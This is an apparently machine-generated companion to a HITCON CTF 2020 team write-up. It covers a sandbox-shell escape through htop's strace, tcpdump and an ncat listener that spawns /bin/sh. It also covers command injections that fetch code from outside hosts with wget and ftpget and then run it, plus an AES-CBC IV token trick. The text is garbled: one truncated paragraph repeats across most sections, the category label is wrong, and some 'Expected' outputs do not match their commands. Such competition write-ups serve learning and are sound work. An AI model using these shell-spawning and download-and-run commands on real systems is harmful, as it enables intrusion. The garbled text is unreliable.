# HITCON CTF 2020

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B6FD8811828AE3BE`
> Repository: balsn/ctf_writeup
> Original path: 20201128-hitconctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20201128-hitconctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 20201128 Hitconctf
**Difficulty:** 

## Description

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call. After enable, we have a new command tcpdump. tcpdump -w can write arbitrary files with some limitation and tcpdump -z can run any system commands. However, we tried tcpdump -z but this version doesn

## Concept

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call. After enable, we have a new command tcpdump. tcpdump -w can write arbitrary files with some limitation and tcpdump -z can run any system commands. However, we tried tcpdump -z but this version doesn

## Objective

Reproduce the documented solution for HITCON CTF 2020 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- oShell
- oShell (command 2)
- Baby Shark
- Solution 1

## Tools

wget, python, pwntools, file, tcpdump, strace, pycryptodome, z3

## Phases

### exploitation: oShell

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call

```bash
tcpdump -n -i eth0 -w /home/oShell/.toprc -U -A udp port 42345 -vvvv
```

**Expected:** compress_savefile failed. Functionality not implemented under your system
...
traceroute -i eth0 -p 42344 -f 12 {target_ip}

### exploitation: oShell (command 2)

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call

Documented artifact:
ncat -klu 42345 -v --sh-exec "echo -e '\npipe\tx\texec /bin/sh 1>&0 2>&0'"

**Expected:** compress_savefile failed. Functionality not implemented under your system
...
traceroute -i eth0 -p 42344 -f 12 {target_ip}

### analysis: Baby Shark

Command injection using ;: Flag: <REDACTED_FLAG>

```bash
ls ; wget kaibro.tw
ls ; sh index.html
```

### exploitation: Solution 1

by @kaibro Command injection using (). Bypass . limitation using decimal ip address. Because wget in busybox cannot specifiy the name without -o, we use ftpget to download the file with a custom filename. Flag: <REDACTED_FLAG>

```bash
ls ()ftpget 921608994:10001 meow123 meow123
ls ()sh meow123
```

### analysis: Solutoin 2

by bookgin

```bash
ls ()python3
ls
find =chr(0x5f)+chr(0x5f)+ ...
find
id ,eval(find)
id
```

### analysis: another secret note

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
open('key','rb').read()
```

### analysis: another secret note (command 2)

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
json.loads('{"a":"z","b":"y"}')
# -> {'a': 'z', 'b': 'y'}
json.loads('{"":"a","":"b"}')
# -> {'': 'b'}
```

### analysis: another secret note (command 3)

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
0123456789ABCDEF
{"secret": "hitc` <- First block
{"": 12,  "t": "  <- Set IV to change first block
{"": 12, "t": "o  <- After Login
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20201128-hitconctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20201128-hitconctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
